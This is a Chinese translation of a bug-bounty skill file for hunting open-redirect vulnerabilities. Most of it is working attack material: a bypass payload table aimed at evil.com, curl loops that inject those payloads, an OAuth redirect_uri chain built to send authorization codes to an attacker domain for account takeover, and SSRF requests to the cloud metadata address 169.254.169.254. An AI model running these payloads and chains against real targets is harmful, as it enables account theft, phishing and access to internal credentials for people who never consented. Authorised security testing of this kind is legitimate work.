---
name: hunt-open-redirect
description: Hunt Open Redirect — all types including low-impact, chained to OAuth token theft → ATO, phishing chains. URL parameter manipulation, JavaScript redirect, meta refresh, header injection. Use when hunting redirect bugs or building ATO chains.
sources: hackerone_public
report_count: 7
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-open-redirect/SKILL.md](../../../../skills/hunt-open-redirect/SKILL.md)

# HUNT-OPEN-REDIRECT — 开放重定向

## 皇冠宝石目标

开放重定向单独存在是 Low。与 OAuth 组成攻击链 = Critical（ATO）。

**最高价值利用链：**

- **开放重定向 → OAuth 授权码窃取** — redirect_uri 包含可信域上的开放重定向 → 授权码发往攻击者 → ATO
- **开放重定向 → 钓鱼** — 用户信任该 URL，因为它以 target.com 开头
- **开放重定向 → SSRF 升级** — 如果服务端跟随重定向 → SSRF
- **开放重定向 → 会话固定** — 强制用户使用预设会话进入登录端点

---

## 攻击面信号

```
?redirect=
?next=
?url=
?return=
?returnTo=
?continue=
?dest=
?destination=
?go=
?forward=
?location=
?target=
?redir=
?redirect_uri=
?callback=
?checkout_url=
?success_url=
?cancel_url=
/logout?returnTo=
/login?next=
/sso?callback=
```

---

## 绕过表

| 技术           | payload                                                              |
| -------------- | -------------------------------------------------------------------- |
| 基础           | `https://evil.com`                                                   |
| 协议相对       | `//evil.com`                                                         |
| 反斜杠绕过     | `/\\evil.com`                                                        |
| At 符号混淆    | `https://target.com@evil.com`                                        |
| 双斜杠         | `//evil.com/%2F..`                                                   |
| URL 编码       | `%2Fevil.com`                                                        |
| 空字节         | `evil.com%00target.com`                                              |
| 空白字符       | `evil.com%09` 或 `%20`                                               |
| JavaScript URI | `javascript:window.location='https://evil.com'`                      |
| Data URI       | `data:text/html,<script>window.location='https://evil.com'</script>` |
| 子域名         | `https://target.com.evil.com`                                        |
| 片段           | `https://evil.com#.target.com`                                       |

---

## 逐步漏洞挖掘方法论

### 阶段 1 — 发现重定向参数

```bash
# Extract all redirect candidates from crawl
cat recon/$TARGET/urls.txt | gf redirect > recon/$TARGET/redirect-candidates.txt
wc -l recon/$TARGET/redirect-candidates.txt

# Less common param names
grep -E "(\?|&)(return|next|dest|go|forward|location|to|jump|target|out|link|logout)" \
  recon/$TARGET/urls.txt >> recon/$TARGET/redirect-candidates.txt
```

### 阶段 2 — 基础测试

```bash
COLLAB="https://evil.com"
cat recon/$TARGET/redirect-candidates.txt | qsreplace "$COLLAB" | while read url; do
  LOC=$(curl -s -I --max-redirs 0 "$url" | grep -i "^location:")
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" --max-redirs 0 "$url")
  [ -n "$LOC" ] && echo "$STATUS | $LOC | $url"
done
```

### 阶段 3 — 绕过技术

```bash
BASE_URL="https://$TARGET/redirect?url="
PAYLOADS=(
  "https://evil.com"
  "//evil.com"
  "/\\evil.com"
  "https://$TARGET@evil.com"
  "https://evil.com%23.$TARGET"
  "https://evil.com%09"
)
for P in "${PAYLOADS[@]}"; do
  LOC=$(curl -s -I --max-redirs 0 "${BASE_URL}${P}" | grep -i "^location:")
  echo "$P → $LOC"
done
```

### 阶段 3b — 基于 DOM 的开放重定向（客户端 sink）

服务端 `Location:` grep 会漏掉完全在 JS 中发生的重定向。来源（`location.hash`/`location.search`/`document.referrer`）被赋给导航 sink。

```bash
grep -rEn "location *=|location\.(href|assign|replace)\(|window\.open\(" recon/$TARGET/ --include="*.js" \
  | grep -iE "location\.(hash|search)|URLSearchParams|getParameter|referrer"
# Confirm in a browser (curl can't): open  https://$TARGET/page#https://evil.com  (or ?url=...)
# Common shape:  var u=new URLSearchParams(location.search).get('url'); location=u;
```

（PortSwigger：基于 DOM 的开放重定向。）

### 阶段 4 — OAuth 链测试

```bash
# If target has OAuth, check if redirect_uri accepts open redirect
grep -i "oauth\|authorize\|redirect_uri" recon/$TARGET/urls.txt | head -20

# Construct OAuth URL with open redirect as redirect_uri
# Normal: redirect_uri=https://target.com/callback
# Attack: redirect_uri=https://target.com/redirect?url=https://evil.com
OAUTH_URL="https://$TARGET/oauth/authorize"
curl -sv "$OAUTH_URL?response_type=code&client_id=CLIENT_ID&redirect_uri=https://$TARGET/redirect%3Furl%3Dhttps%3A%2F%2Fevil.com" 2>&1 | grep -i "location:"
```

### 阶段 5 — 服务端重定向（SSRF 升级）

```bash
# If the app fetches the redirect target server-side (302 fetch follow)
curl -s "https://$TARGET/proxy?url=https://evil.com/redirect-to-169.254.169.254/latest/meta-data/"

# Or: if app makes HTTP request to the redirect destination
curl -s "https://$TARGET/fetch?url=http://169.254.169.254/latest/meta-data/" \
  -H "Cookie: $SESSION"
```

---

## 自动化

```bash
# openredirex
pip3 install openredirex
openredirex -l recon/$TARGET/redirect-candidates.txt -p evil.com

# nuclei
nuclei -u https://$TARGET -t redirect/ -severity medium,high

# gf + qsreplace
cat recon/$TARGET/urls.txt | gf redirect | qsreplace "https://evil.com" | \
  xargs -I{} curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" --max-redirs 0 {}
```

---

## 利用链表

| 开放重定向发现项 | 链接到                  | 影响                 |
| ---------------- | ----------------------- | -------------------- |
| 任意开放重定向   | OAuth redirect_uri 绕过 | 授权码窃取 → ATO     |
| 任意开放重定向   | 使用目标域名的钓鱼 URL  | 社会工程             |
| 服务端重定向     | 通过跟随重定向的 SSRF   | 内部服务访问         |
| 登出重定向       | 会话固定                | 使用已知会话强制登录 |

---

## 验证

✅ 响应中的 Location 头指向 evil.com（你控制的域）
✅ 浏览器跟随重定向到攻击者控制的页面

**严重性：**

- 仅重定向：Low（大多数项目）
- 与 OAuth 授权码窃取组成攻击链 → ATO：High/Critical
- 与品牌名钓鱼组成攻击链：Low-Medium
- 服务端 → SSRF：High
